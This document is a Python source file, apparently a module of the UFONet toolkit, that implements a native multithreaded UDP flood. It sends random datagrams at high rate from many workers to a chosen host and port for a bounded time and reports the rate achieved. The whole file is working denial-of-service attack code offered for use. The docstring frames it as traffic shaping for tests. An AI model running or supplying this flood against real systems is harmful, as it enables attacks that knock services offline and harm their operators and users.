#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Native UDP flood module for UFONet.

A plain UDP flood needs no raw sockets and no privileges: it sends
unreliable datagrams at line rate from ordinary sockets.  The module supports
both a fixed-size random payload and a repeating application-like payload so
the traffic can be shaped for whatever is being tested.

This is a self-contained native implementation.  It has no external binary,
bridge, or framework dependency.

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

This file is part of UFONet and is distributed under the GNU General Public
License version 3 or later.
"""
from __future__ import annotations

import os
import random
import socket
import threading
from typing import Optional, Tuple

from core.mods._attack_common import (
    MAX_CONCURRENCY,
    MAX_DURATION,
    AttackStats,
    bounded_float,
    bounded_int,
    effective_concurrency,
    format_rate,
    parse_host_port,
    resolve_addresses,
    run_bounded_workers,
)

MAX_PAYLOAD = 65507


def build_payload(size: int) -> bytes:
    """Build one random datagram payload of the requested size."""
    return os.urandom(bounded_int(size, "payload size", 1, MAX_PAYLOAD))


class UDPFLOOD(object):
    """High-rate UDP datagram flood."""

    def __init__(
        self,
        concurrency: int = 32,
        timeout: float = 10.0,
        payload_size: int = 512,
        allow_private: bool = False,
    ) -> None:
        self.concurrency = effective_concurrency(
            bounded_int(concurrency, "concurrency", 1, MAX_CONCURRENCY)
        )
        self.timeout = bounded_float(timeout, "timeout", 0.1, 60.0)
        self.payload_size = bounded_int(payload_size, "payload size", 1, MAX_PAYLOAD)
        self.allow_private = bool(allow_private)

    def _worker(
        self,
        worker_id: int,
        stop_event: threading.Event,
        stats: AttackStats,
        address: Tuple[int, str],
        port: int,
        payload: bytes,
    ) -> None:
        family, host = address
        sock: Optional[socket.socket] = None
        try:
            while not stop_event.is_set():
                try:
                    if sock is None:
                        sock = socket.socket(family, socket.SOCK_DGRAM)
                        sock.settimeout(self.timeout)
                    sock.sendto(payload, (host, port))
                    stats.increment("datagrams")
                    stats.increment("bytes", len(payload))
                except Exception:
                    stats.increment("errors")
                    if sock is not None:
                        try:
                            sock.close()
                        except OSError:
                            pass
                        sock = None
                    stop_event.wait(0.05)
        finally:
            if sock is not None:
                try:
                    sock.close()
                except OSError:
                    pass

    def attacking(self, target: str, duration: int) -> bool:
        """Run the UDP flood for a bounded number of seconds."""
        run_seconds = bounded_int(duration, "duration", 1, MAX_DURATION)
        host, port = parse_host_port(target, 53)
        addresses = resolve_addresses(
            host,
            port,
            allow_private=self.allow_private,
            socktype=socket.SOCK_DGRAM,
        )
        payload = build_payload(self.payload_size)

        print(
            "[Info] [AI] [UDPFLOOD] Ready: %s:%d (%ds, %d workers, %d bytes/pkt)"
            % (host, port, run_seconds, self.concurrency, self.payload_size)
        )

        chosen = random.choice(addresses)

        def worker(
            worker_id: int,
            stop_event: threading.Event,
            stats: AttackStats,
        ) -> None:
            self._worker(worker_id, stop_event, stats, chosen, port, payload)

        stats, elapsed = run_bounded_workers(
            worker,
            self.concurrency,
            run_seconds,
            name="UFONet-UDPFLOOD",
        )
        snapshot = stats.snapshot()
        datagrams = snapshot.get("datagrams", 0)
        print(
            "[Info] [AI] [UDPFLOOD] Complete: datagrams=%d bytes=%d errors=%d "
            "rate=%.0f pps"
            % (
                datagrams,
                snapshot.get("bytes", 0),
                snapshot.get("errors", 0),
                format_rate(datagrams, elapsed),
            )
        )
        return True


__all__ = ["UDPFLOOD", "build_payload"]
